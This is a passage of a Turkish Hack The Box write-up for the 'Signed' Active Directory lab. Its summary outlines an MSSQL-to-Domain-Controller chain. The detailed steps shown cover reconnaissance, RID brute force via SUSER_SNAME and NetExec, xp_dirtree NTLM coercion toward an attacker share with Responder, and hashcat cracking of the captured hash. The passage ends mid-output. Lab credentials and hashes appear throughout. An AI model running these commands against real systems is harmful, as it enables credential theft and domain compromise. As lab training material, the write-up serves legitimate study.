---
title: "Hack The Box — Signed Writeup"
date: "2026-12-09"
tags: ["MSSQL", "RID Brute Force", "NTLM Coercion", "Responder", "NetNTLMv2 Cracking", "Silver Ticket", "Kerberos PAC Abuse", "xp_cmdshell", "Chisel Pivoting", "OPENROWSET BULK", "CRTP"]
excerpt: "Dışarıya yalnızca MSSQL portu açık bir Active Directory ortamında, düşük yetkili bir SQL hesabıyla RID brute-force tekniğiyle domain kullanıcı/grup haritasının çıkarılması, xp_dirtree ile tetiklenen NTLM coercion sonucu bir servis hesabının hash'inin yakalanıp kırılması, ardından bu hesabın NT hash'iyle üretilen ve Kerberos PAC'ine sahte grup üyeliği (IT) enjekte eden bir Silver Ticket ile MSSQL üzerinde sahte sysadmin yetkisi kazanılması, xp_cmdshell ve bir Chisel SOCKS tüneli üzerinden işletim sistemine inilmesi ve son olarak xp_cmdshell'in erişemediği bir dosyanın OPENROWSET(BULK) ile doğrudan SQL motoru üzerinden okunarak Domain Controller'da root flag'e ulaşılması."
read: "20 dk"
---

## 1. Executive Summary

Bu değerlendirme, gerçek dünya Windows sızma testlerinde sıkça karşılaşılan bir senaryoyu simüle etmektedir: teste, `signed.htb` Active Directory ortamındaki Domain Controller'ın (`DC01`) MSSQL servisine erişim sağlayan düşük yetkili bir kimlik bilgisiyle (**`scott`**) başlanmıştır. Harici tarama, bu ortamda **yalnızca `1433/tcp` (MSSQL)** portunun açık olduğunu, diğer tüm portların filtrelendiğini göstermiştir — bu da tüm saldırı yüzeyinin SQL Server üzerinden geçmesi gerektiği anlamına gelmektedir.

`scott` hesabı MSSQL'de yalnızca `guest` bağlamında çalışmakta ve doğrudan dosya sistemi veya komut çalıştırma yeteneği sunmamaktadır. Bununla birlikte, `SUSER_SNAME()`/`SUSER_SID()` fonksiyonları ve NetExec'in `--rid-brute` özelliği kullanılarak, SQL Server'ın kimlik doğrulama altyapısı (SID çözümleme) suistimal edilmiş ve tüm domain kullanıcı/grup listesi (RID numaralarıyla birlikte) çıkarılmıştır. Bu listede dikkat çeken **`mssqlsvc`** servis hesabı, `xp_dirtree` ile tetiklenen bir **NTLM coercion** saldırısıyla (Responder) ağ üzerinden NetNTLMv2 hash'i yakalanarak ele geçirilmiş ve `hashcat` ile kırılmıştır.

`mssqlsvc` ile yapılan kimlik doğrulamasında, **`SIGNED\IT`** adlı Windows grubunun MSSQL'de **sysadmin** server rolüne sahip olduğu tespit edilmiştir. Bu bilgi ve `mssqlsvc`'nin kırılan parolasından türetilen NT hash kullanılarak, Kerberos **Silver Ticket** tekniğiyle, bilet içindeki PAC (Privilege Attribute Certificate) yapısına **`IT` grubunun RID'i sahte olarak enjekte edilmiş**; SQL Server bu Kerberos biletine (krbtgt doğrulaması olmadan, yalnızca servisin kendi anahtarıyla) güvendiği için saldırgan **sysadmin** yetkisiyle oturum açmıştır. Ardından `xp_cmdshell` etkinleştirilip işletim sistemi seviyesinde bir PowerShell reverse shell elde edilmiş; bu kabuk üzerinden **Chisel** ile bir SOCKS5 tüneli kurularak, yalnızca `1433` dışarı açık olan ortamda dahili erişim genişletilmiştir. Son olarak, xp_cmdshell'in erişemediği `Administrator` masaüstündeki `root.txt` dosyası, SQL motorunun kendi ayrıcalıklı bağlamını kullanan **`OPENROWSET(BULK ...)`** fonksiyonuyla doğrudan okunarak Domain Controller'ın tam ele geçirildiği doğrulanmıştır.

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **SQL Server'ın SID çözümleme davranışı, bir servis hesabına yönelik NTLM coercion, bir Windows grubuna tanınan aşırı geniş sysadmin yetkisi ve Kerberos PAC doğrulamasının SQL Server tarafında atlanması** üzerinden Domain Controller'ın tamamı ele geçirilmiştir.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC01.SIGNED.HTB` |
| IP | `10.129.242.173` |
| Domain | `SIGNED.HTB` (NetBIOS: `SIGNED`) |
| Kritik Servisler | MSSQL (1433) — harici olarak tek açık port |
| Başlangıç Erişimi | **Verilen (gerçek dünya senaryosu)**: `scott` / `Sm230#C5NatH` (MSSQL erişimi) |

---

## 3. Cyber Kill Chain Özeti

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif ve Düşük Yetkili MSSQL Erişimi** | Nmap taramasında yalnızca `1433/tcp` açık bulundu. Verilen `scott` kimlik bilgisiyle MSSQL'e bağlanılıp yetkiler (`guest@master`, sysadmin değil) ve mevcut veritabanları/konfigürasyonlar sistematik olarak haritalandı. | §5.1 – §5.4 |
| 2 | **RID Brute-Force ile Domain Keşfi** | `SUSER_SID`/`SUSER_SNAME` ile manuel SID çözümleme denendi, ardından `nxc --rid-brute` ile tüm domain kullanıcı ve gruplarının (RID numaralarıyla) tam listesi çıkarıldı; `mssqlsvc` servis hesabı öne çıktı. | §5.5 – §5.6 |
| 3 | **NTLM Coercion ile mssqlsvc Kimlik Bilgisinin Ele Geçirilmesi** | `xp_dirtree` ile SQL Server, saldırgan kontrolündeki bir UNC yoluna yönlendirildi; Responder ile `mssqlsvc`'nin NetNTLMv2 hash'i yakalanıp `hashcat` ile kırıldı. | §5.7 – §5.9 |
| 4 | **Silver Ticket + PAC Grup Enjeksiyonu ile Sahte Sysadmin** | `mssqlsvc` ile girişte `SIGNED\IT` grubunun sysadmin olduğu görüldü; bu grubun RID'i hesaplanıp `mssqlsvc`'nin NT hash'iyle üretilen bir Silver Ticket'ın PAC'ine enjekte edilerek MSSQL'de sysadmin (`dbo`) yetkisi kazanıldı. | §5.10 – §5.14 |
| 5 | **xp_cmdshell, Reverse Shell ve Chisel ile Pivot** | `xp_cmdshell` etkinleştirilip User Flag okundu; ardından tam etkileşimli bir PowerShell reverse shell alındı ve Chisel ile dahili bir SOCKS5 tüneli kuruldu. | §5.15 – §5.18 |
| 6 | **OPENROWSET(BULK) ile Dosya Okuma Bypass'ı (Final)** | `xp_cmdshell`'in OS seviyesinde erişemediği `root.txt`, Domain Admins + IT gruplarını birlikte taşıyan yeni bir Silver Ticket ile yeniden bağlanılıp `OPENROWSET(BULK ...)` kullanılarak doğrudan SQL motoru bağlamından okundu. | §5.19 – §5.21 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → yalnızca 1433/tcp (MSSQL) açık, tüm diğer portlar filtreli
      │
      ▼
[impacket-mssqlclient — scott] → guest@master, sysadmin değil
      │ SUSER_SID / SUSER_SNAME ile manuel SID keşfi
      ▼
[nxc mssql --rid-brute] → tam domain kullanıcı/grup listesi (mssqlsvc dahil)
      │
      ▼
[xp_dirtree \\saldırgan-ip\share + Responder] → mssqlsvc NTLMv2 hash yakalandı
      │
      ▼
[hashcat -m 5600, rockyou.txt] → mssqlsvc:purPLE9795!@
      │
      ▼
[impacket-mssqlclient -windows-auth — mssqlsvc] → guest@master
      │ enum_logins → SIGNED\IT grubu: sysadmin=1 (KRİTİK BULGU)
      ▼
[SUSER_SID('SIGNED\IT') + SID decode] → domain SID + IT grubu RID (1105)
      │ NT hash hesapla (MD4/UTF-16LE) → ef699384c3285c54128a3ee1ddb1a0cc
      ▼
[impacket-ticketer — Silver Ticket, -groups 1105] → PAC'e IT grubu enjekte edildi
      │
      ▼
[impacket-mssqlclient -k] → SIGNED\Administrator dbo@master (SAHTE SYSADMIN)
      │
      ▼
[enable_xp_cmdshell] → USER FLAG (xp_cmdshell type user.txt)
      │ PowerShell reverse shell tetiklendi
      ▼
[Reverse Shell] → signed\mssqlsvc (whoami /all: Domain Admins YOK — gerçek OS yetkisi düşük)
      │ xp_cmdshell type root.txt → Access is denied
      ▼
[Chisel — reverse SOCKS tüneli] → yalnızca 1433 dışarı açıkken dahili pivot imkânı
      │
      ▼
[impacket-ticketer — groups '512,1105'] → Domain Admins + IT birlikte PAC'e enjekte edildi
      │
      ▼
[proxychains + impacket-mssqlclient -k] → SIGNED\mssqlsvc dbo@master (yeniden sysadmin)
      │
      ▼
[OPENROWSET(BULK 'C:\Users\Administrator\Desktop\root.txt')] → ROOT FLAG
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.242.173 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-09 11:13 -0500
Nmap scan report for 10.129.242.173
Host is up (0.15s latency).
Not shown: 65534 filtered tcp ports (no-response)
PORT     STATE SERVICE  VERSION
1433/tcp open  ms-sql-s Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-ntlm-info:
|   10.129.242.173:1433:
|     Target_Name: SIGNED
|     NetBIOS_Domain_Name: SIGNED
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: SIGNED.HTB
|     DNS_Computer_Name: DC01.SIGNED.HTB
|     DNS_Tree_Name: SIGNED.HTB
|_    Product_Version: 10.0.17763
|_ssl-date: 2026-12-09T16:14:30+00:00; +1s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-09T16:13:18
|_Not valid after:  2056-12-09T16:13:18
| ms-sql-info:
|   10.129.242.173:1433:
|     Version:
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
```

**Gözlem:** `Not shown: 65534 filtered tcp ports` — bu, hedefin güvenlik duvarının **yalnızca MSSQL'i** dışarıya açtığını, Kerberos (88), LDAP (389), SMB (445) gibi standart AD portlarının harici olarak erişilemez olduğunu gösteriyor. Bu, tüm saldırı yüzeyini MSSQL servisi üzerinden ilerletmeyi zorunlu kılıyor ve ileride (bkz. §5.17) bir **pivot tüneli** ihtiyacını doğuracak.

---

### 5.2 İlk Bağlantı ve Kimlik Doğrulama Bağlamı

```bash
impacket-mssqlclient scott:'Sm230#C5NatH'@10.129.242.173
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (scott  guest@master)> select @@version;

--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)
	Oct  8 2022 05:58:25
	Copyright (C) 2022 Microsoft Corporation
	Developer Edition (64-bit) on Windows Server 2019 Standard 10.0 <X64> (Build 17763: ) (Hypervisor)

SQL (scott  guest@master)> select SUSER_SNAME(), ORIGINAL_LOGIN();

-----   -----
scott   scott
SQL (scott  guest@master)> SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
                is_sysadmin
-----   -----   -----------
guest   guest             0
```

**Analiz:** `scott`, sunucuda geçerli bir SQL_LOGIN olsa da veritabanı seviyesinde **`guest`** bağlamına düşüyor ve **sysadmin değil** (`is_sysadmin: 0`). Bu, doğrudan dosya sistemi/komut erişimi için ek bir yetki yükseltme adımı gerektiğini gösteriyor.

---

### 5.3 Bulgu #1 — Sunucu ve Veritabanı Yetkilerinin Haritalanması

```sql
SELECT name, state_desc FROM sys.databases;
```
```text
name     state_desc
------   ----------
master   ONLINE
tempdb   ONLINE
model    ONLINE
msdb     ONLINE
```

```sql
SELECT permission_name, state_desc FROM sys.fn_my_permissions(NULL, 'SERVER');
```
```text
ERROR(DC01): Line 1: Invalid column name 'state_desc'.
```

**Not:** `sys.fn_my_permissions` tablo değerli fonksiyonu `state_desc` değil `subentity_name` kolonunu döndürüyor; bu, sözdizimi hatası, sorgu düzeltilerek devam edildi.

```sql
SELECT permission_name, subentity_name FROM sys.fn_my_permissions(NULL, 'SERVER');
```
```text
permission_name     subentity_name
-----------------   --------------
CONNECT SQL
VIEW ANY DATABASE
```

```sql
SELECT name, type_desc, is_disabled FROM sys.server_principals;
```
```text
name                                  type_desc     is_disabled
-----------------------------------   -----------   -----------
sa                                    SQL_LOGIN               0
public                                SERVER_ROLE             0
sysadmin                              SERVER_ROLE             0
securityadmin                         SERVER_ROLE             0
serveradmin                           SERVER_ROLE             0
setupadmin                            SERVER_ROLE             0
processadmin                          SERVER_ROLE             0
diskadmin                             SERVER_ROLE             0
dbcreator                             SERVER_ROLE             0
bulkadmin                             SERVER_ROLE             0
##MS_ServerStateReader##              SERVER_ROLE             0
##MS_ServerStateManager##             SERVER_ROLE             0
##MS_DefinitionReader##               SERVER_ROLE             0
##MS_DatabaseConnector##              SERVER_ROLE             0
##MS_DatabaseManager##                SERVER_ROLE             0
##MS_LoginManager##                   SERVER_ROLE             0
##MS_SecurityDefinitionReader##       SERVER_ROLE             0
##MS_PerformanceDefinitionReader##    SERVER_ROLE             0
##MS_ServerSecurityStateReader##      SERVER_ROLE             0
##MS_ServerPerformanceStateReader##   SERVER_ROLE             0
scott                                 SQL_LOGIN               0
```

```sql
SELECT sp.name AS login, sr.name AS role
FROM sys.server_role_members rm
JOIN sys.server_principals sp ON rm.member_principal_id = sp.principal_id
JOIN sys.server_principals sr ON rm.role_principal_id = sr.principal_id;
```
```text
login   role
-----   --------
sa      sysadmin
```

**Neden önemli:** `scott`'un görebildiği `sys.server_principals` görünümünde yalnızca **`sa`**'nın sysadmin olduğu görünüyor — ancak bu görünüm, `scott`'un **görme yetkisi olan** nesnelerle sınırlı; gerçekte sysadmin olan başka hesaplar (örn. bir Windows grubu) bu listede henüz görünmüyor. Bu durum ileride (§5.11) `mssqlsvc` ile bağlanınca netleşecek.

```sql
SELECT name, value_in_use FROM sys.configurations WHERE name IN ('xp_cmdshell','show advanced options','Ole Automation Procedures');
```
```text
```
```sql
SELECT name, value, value_in_use FROM sys.configurations;
```
```text
```

**Not:** Her iki sorgu da boş döndü. `sys.configurations` görünümü, sorguyu çalıştıran oturumun **`VIEW SERVER STATE`** yetkisine sahip olmasını gerektiriyor; `scott`'ta bu yetki olmadığı için SQL Server hata vermek yerine sessizce 0 satır döndürüyor.

```sql
SELECT DB_NAME(), SYSTEM_USER, @@VERSION;
```
```text

Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)
	Oct  8 2022 05:58:25
	Copyright (C) 2022 Microsoft Corporation
	Developer Edition (64-bit) on Windows Server 2019 Standard 10.0 <X64> (Build 17763: ) (Hypervisor)
   Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)
	Oct  8 2022 05:58:25
	Copyright (C) 2022 Microsoft Corporation
	Developer Edition (64-bit) on Windows Server 2019 Standard 10.0 <X64> (Build 17763: ) (Hypervisor)
   Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)
	Oct  8 2022 05:58:25
	Copyright (C) 2022 Microsoft Corporation
	Developer Edition (64-bit) on Windows Server 2019 Standard 10.0 <X64> (Build 17763: ) (Hypervisor)

SQL (scott  guest@master)> SELECT name FROM sys.databases;
name
------
master
tempdb
model
msdb
SQL (scott  guest@master)> SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;
TABLE_SCHEMA   TABLE_NAME
------------   ----------------
dbo            spt_fallback_db
dbo            spt_fallback_dev
dbo            spt_fallback_usg
dbo            spt_values
dbo            spt_monitor
SQL (scott  guest@master)> SELECT servicename, service_account FROM sys.dm_server_services;
ERROR(DC01): Line 1: VIEW SERVER PERFORMANCE STATE permission was denied on object 'server', database 'master'.
ERROR(DC01): Line 1: The user does not have permission to perform this action.
SQL (scott  guest@master)> SELECT name FROM master.sys.objects WHERE type = 'U';
name
----------------
spt_fallback_db
spt_fallback_dev
spt_fallback_usg
spt_monitor
```

**Analiz:** `master` veritabanında kullanıcı tanımlı bir tablo yok (yalnızca sistem artığı `spt_*` tabloları) ve `scott` ile erişilebilen veritabanları (`master, tempdb, model, msdb`) hiçbirinde hassas veri bulunmuyor. Servis hesabı bilgisi (`sys.dm_server_services`) `VIEW SERVER PERFORMANCE STATE` eksikliği nedeniyle reddedildi — bu da ileride servis hesabı adını (`mssqlsvc`) başka bir yoldan (RID brute-force) bulmamız gerektiğini gösteriyor.

---

### 5.4 Bulgu #2 — xp_cmdshell Erişiminin Doğrulanması (Negatif Sonuç)

```sql
SELECT permission_name FROM sys.fn_my_permissions(NULL, 'DATABASE');
```
```text
permission_name
-----------------------------------------
CONNECT
VIEW ANY COLUMN ENCRYPTION KEY DEFINITION
VIEW ANY COLUMN MASTER KEY DEFINITION
```

```sql
SELECT name, value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell';
```
```text
```

```sql
SELECT HAS_PERMS_BY_NAME(NULL, NULL, 'VIEW SERVER STATE') AS view_server_state;
```
```text
view_server_state
-----------------
                0
```

```sql
SELECT OBJECT_ID('sys.xp_cmdshell') AS xp_cmdshell_id;
```
```text
xp_cmdshell_id
--------------
   -1008137134
```

```sql
SELECT HAS_PERMS_BY_NAME('sys.xp_cmdshell', 'OBJECT', 'EXECUTE') AS can_execute;
```
```text
can_execute
-----------
          0
```

**Neden bu önemli:** `xp_cmdshell` genişletilmiş saklı yordamı **var** (`OBJECT_ID` bir değer döndürüyor), ama `scott`'un üzerinde **EXECUTE** izni yok (`can_execute: 0`) ve zaten etkinleştirilmiş de değil. Bu, `scott` ile doğrudan komut çalıştırmanın mümkün olmadığını kesinleştiriyor — devam etmek için ya sysadmin bir hesaba ya da farklı bir yetki yükseltme yoluna ihtiyaç var.

```sql
enum_impersonate
```
```text
execute as   database   permission_name   state_desc   grantee   grantor
----------   --------   ---------------   ----------   -------   -------
```

```sql
enum_links
```
```text
SRV_NAME   SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE   SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT
--------   ----------------   -----------   --------------   ------------------   ------------   -------
DC01       SQLNCLI            SQL Server    DC01             NULL                 NULL           NULL
Linked Server   Local Login   Is Self Mapping   Remote Login
-------------   -----------   ---------------   ------------
```

```sql
select @@SERVERNAME;
```
```text

----
DC01
```

```sql
enum_logins
```
```text
name    type_desc   is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
-----   ---------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa      SQL_LOGIN             0          1               0             0            0              0           0           0           0
scott   SQL_LOGIN             0          0               0             0            0              0           0           0           0
```

**Analiz:** `scott` için impersonation zinciri ve dış bağlantılı sunucular (linked servers) bir çıkmaz sokak — yalnızca `DC01`'in kendisine işaret eden bir self-referans var. `enum_logins`, `scott`'un görüş alanında yalnızca `sa` ve kendisini gösteriyor; bu da ileride `mssqlsvc` ile bağlanınca **farklı ve çok daha zengin bir login listesinin** ortaya çıkacağının habercisi (bkz. §5.11).

---

### 5.5 Bulgu #3 — Manuel SID Çözümleme ile Keşif

```sql
xp_dirtree "C:\"
```
```text
subdirectory   depth   file
------------   -----   ----
```

**Not:** Boş sonuç — `scott`'un bu genişletilmiş saklı yordamı çağırabilmesi (public varsayılan izni), ama dosya sistemi erişiminin olmaması nedeniyle hiçbir satır dönmüyor. Bu, ileride (§5.7) aynı fonksiyonun **ağ üzerinden kimlik doğrulama tetiklemek** için farklı bir amaçla (yerel değil, uzak bir UNC yoluna) kullanılacağının ilk denemesi.

```sql
SELECT SUSER_SID('SIGNED\Administrator');
```
```text

-----------------------------------------------------------
b'0105000000000005150000005b7bb0f398aa2245ad4a1ca4f4010000'
```

```sql
SELECT SUSER_SNAME(0x0105000000000005150000005b7bb0f398aa2245ad4a1ca4f4010000);
```
```text

--------------------
SIGNED\Administrator
```

```sql
SELECT SUSER_SNAME(0x0105000000000005150000005b7bb0f398aa2245ad4a1ca4f5010000);
```
```text

------------
SIGNED\Guest
```

**Neden bu kritik:** `SUSER_SID`/`SUSER_SNAME`, MSSQL'in Windows SID'lerini çözümleyen yerleşik fonksiyonları — ve bunu kullanmak için **herhangi bir özel yetki gerekmiyor**. Son 4 baytı (RID) değiştirerek (`f4010000` → RID 500/Administrator, `f5010000` → RID 501/Guest) sıradaki her RID'i tek tek deneyip hangi kullanıcı/gruba karşılık geldiğini öğrenmek mümkün — klasik bir **RID brute-force** tekniğinin manuel kanıtı. Bu, aşağıdaki otomatik taramanın neden işe yaradığını gösteriyor.

---

### 5.6 Bulgu #4 — Otomatik RID Brute-Force ile Tam Domain Haritası

```bash
nxc mssql 10.129.242.173 -u scott -p 'Sm230#C5NatH' --local-auth --rid-brute
```
```text
MSSQL       10.129.242.173  1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB) (EncryptionReq:False)
MSSQL       10.129.242.173  1433   DC01             [+] DC01\scott:Sm230#C5NatH
MSSQL       10.129.242.173  1433   DC01             498: SIGNED\Enterprise Read-only Domain Controllers
MSSQL       10.129.242.173  1433   DC01             500: SIGNED\Administrator
MSSQL       10.129.242.173  1433   DC01             501: SIGNED\Guest
MSSQL       10.129.242.173  1433   DC01             502: SIGNED\krbtgt
MSSQL       10.129.242.173  1433   DC01             512: SIGNED\Domain Admins
MSSQL       10.129.242.173  1433   DC01             513: SIGNED\Domain Users
MSSQL       10.129.242.173  1433   DC01             514: SIGNED\Domain Guests
MSSQL       10.129.242.173  1433   DC01             515: SIGNED\Domain Computers
MSSQL       10.129.242.173  1433   DC01             516: SIGNED\Domain Controllers
MSSQL       10.129.242.173  1433   DC01             517: SIGNED\Cert Publishers
MSSQL       10.129.242.173  1433   DC01             518: SIGNED\Schema Admins
MSSQL       10.129.242.173  1433   DC01             519: SIGNED\Enterprise Admins
MSSQL       10.129.242.173  1433   DC01             520: SIGNED\Group Policy Creator Owners
MSSQL       10.129.242.173  1433   DC01             521: SIGNED\Read-only Domain Controllers
MSSQL       10.129.242.173  1433   DC01             522: SIGNED\Cloneable Domain Controllers
MSSQL       10.129.242.173  1433   DC01             525: SIGNED\Protected Users
MSSQL       10.129.242.173  1433   DC01             526: SIGNED\Key Admins
MSSQL       10.129.242.173  1433   DC01             527: SIGNED\Enterprise Key Admins
MSSQL       10.129.242.173  1433   DC01             553: SIGNED\RAS and IAS Servers
MSSQL       10.129.242.173  1433   DC01             571: SIGNED\Allowed RODC Password Replication Group
MSSQL       10.129.242.173  1433   DC01             572: SIGNED\Denied RODC Password Replication Group
MSSQL       10.129.242.173  1433   DC01             1000: SIGNED\DC01$
MSSQL       10.129.242.173  1433   DC01             1101: SIGNED\DnsAdmins
MSSQL       10.129.242.173  1433   DC01             1102: SIGNED\DnsUpdateProxy
MSSQL       10.129.242.173  1433   DC01             1103: SIGNED\mssqlsvc
MSSQL       10.129.242.173  1433   DC01             1104: SIGNED\HR
MSSQL       10.129.242.173  1433   DC01             1105: SIGNED\IT
MSSQL       10.129.242.173  1433   DC01             1106: SIGNED\Finance
MSSQL       10.129.242.173  1433   DC01             1107: SIGNED\Developers
MSSQL       10.129.242.173  1433   DC01             1108: SIGNED\Support
MSSQL       10.129.242.173  1433   DC01             1109: SIGNED\oliver.mills
MSSQL       10.129.242.173  1433   DC01             1110: SIGNED\emma.clark
MSSQL       10.129.242.173  1433   DC01             1111: SIGNED\liam.wright
MSSQL       10.129.242.173  1433   DC01             1112: SIGNED\noah.adams
MSSQL       10.129.242.173  1433   DC01             1113: SIGNED\ava.morris
MSSQL       10.129.242.173  1433   DC01             1114: SIGNED\sophia.turner
MSSQL       10.129.242.173  1433   DC01             1115: SIGNED\james.morgan
MSSQL       10.129.242.173  1433   DC01             1116: SIGNED\mia.cooper
MSSQL       10.129.242.173  1433   DC01             1117: SIGNED\elijah.brooks
MSSQL       10.129.242.173  1433   DC01             1118: SIGNED\isabella.evans
MSSQL       10.129.242.173  1433   DC01             1119: SIGNED\lucas.murphy
MSSQL       10.129.242.173  1433   DC01             1120: SIGNED\william.johnson
MSSQL       10.129.242.173  1433   DC01             1121: SIGNED\charlotte.price
MSSQL       10.129.242.173  1433   DC01             1122: SIGNED\henry.bennett
MSSQL       10.129.242.173  1433   DC01             1123: SIGNED\amelia.kelly
MSSQL       10.129.242.173  1433   DC01             1124: SIGNED\jackson.gray
MSSQL       10.129.242.173  1433   DC01             1125: SIGNED\harper.diaz
MSSQL       10.129.242.173  1433   DC01             1126: SIGNED\SQLServer2005SQLBrowserUser$DC01
```

**Etki:** Tek bir komutla **port 445/389 hiç açık olmadan**, yalnızca MSSQL üzerinden tüm domain kullanıcı ve grup yapısı çıkarıldı. İki satır özellikle öne çıkıyor: **`1103: SIGNED\mssqlsvc`** (SQL Server'ın kendi servis hesabı — bir sonraki hedefimiz) ve **`1105: SIGNED\IT`** (bir departman grubu — ileride bu grubun MSSQL'de sysadmin olduğu ortaya çıkacak, bkz. §5.11).

---

### 5.7 Bulgu #5 — xp_dirtree ile NTLM Coercion (CWE-294)

`mssqlsvc`'nin parolasını doğrudan bilmiyoruz, ama SQL Server servis hesabını **kendi isteğimizle bir UNC yoluna** yönlendirip NTLM kimlik doğrulaması yapmaya zorlayabiliriz:

**Adım 1 — Kali'de Responder'ı başlat:**

```bash
responder -I tun0
```

**Adım 2 — scott oturumundan saldırgan paylaşımına yönlendir:**

```sql
xp_dirtree \\10.10.14.24\share
```
```text
subdirectory   depth   file
------------   -----   ----
```

**Adım 3 — Responder'da yakalanan NetNTLMv2 hash'i:**

```text
[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.242.173
[SMB] NTLMv2-SSP Username : SIGNED\mssqlsvc
[SMB] NTLMv2-SSP Hash     : mssqlsvc::SIGNED:50509cb5ba65c052:943229382CBFFD9569836C0C70B7ACB7:010100000000000080014C28D087DD01DA397FE30179947A00000000020008004500550050004A0001001E00570049004E002D0030005900330033003600580034004B0051003600310004003400570049004E002D0030005900330033003600580034004B005100360031002E004500550050004A002E004C004F00430041004C00030014004500550050004A002E004C004F00430041004C00050014004500550050004A002E004C004F00430041004C000700080080014C28D087DD010600040002000000080030003000000000000000000000000030000088DA44C383B4DDB5BD0533ED9EDDA99BD7CD639DF10708E93A6F4CA89ABF22E10A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00320034000000000000000000
```

**Neden önemli:** `xp_dirtree`, veritabanı sahipliği gerekmeyen genişletilmiş bir saklı yordam; MSSQL servisinin kendisi, kendi Windows hesabı (`mssqlsvc`) bağlamında UNC yoluna erişmeye çalışıyor ve bu girişim bize NTLMv2 kimlik doğrulama materyalini teslim ediyor.

---

### 5.8 Bulgu #6 — NetNTLMv2 Hash Kırılması

```bash
cat mssqlsvc
```
```text
mssqlsvc::SIGNED:50509cb5ba65c052:943229382CBFFD9569836C0C70B7ACB7:010100000000000080014C28D087DD01DA397FE30179947A00000000020008004500550050004A0001001E00570049004E002D0030005900330033003600580034004B0051003600310004003400570049004E002D0030005900330033003600580034004B005100360031002E004500550050004A002E004C004F00430041004C00030014004500550050004A002E004C004F00430041004C00050014004500550050004A002E004C004F00430041004C000700080080014C28D087DD010600040002000000080030003000000000000000000000000030000088DA44C383B4DDB5BD0533ED9EDDA99BD7CD639DF10708E93A6F4CA89ABF22E10A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00320034000000000000000000
```

```bash
hashcat mssqlsvc /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting in autodetect mode

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (3230 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

MSSQLSVC::SIGNED:50509cb5ba65c052:943229382cbffd9569836c0c70b7acb7:010100000000000080014c28d087dd01da397fe30179947a00000000020008004500550050004a0001001e00570049004e002d0030005900330033003600580034004b0051003600310004003400570049004e002d0030005900330033003600580034004b005100360031002e004500550050004a002e004c004f00430041004c00030014004500550050004a002e004c004f00430041004c00050014004500550050004a002e004c004f00430041004c000700080080014c28d087dd010600040002000000080030003000000000000000000000000030000088da44c383b4ddb5bd0533ed9edda99bd7cd639df10708e93a6f4ca89abf22e10a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e00320034000000000000000000:purPLE9795!@

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
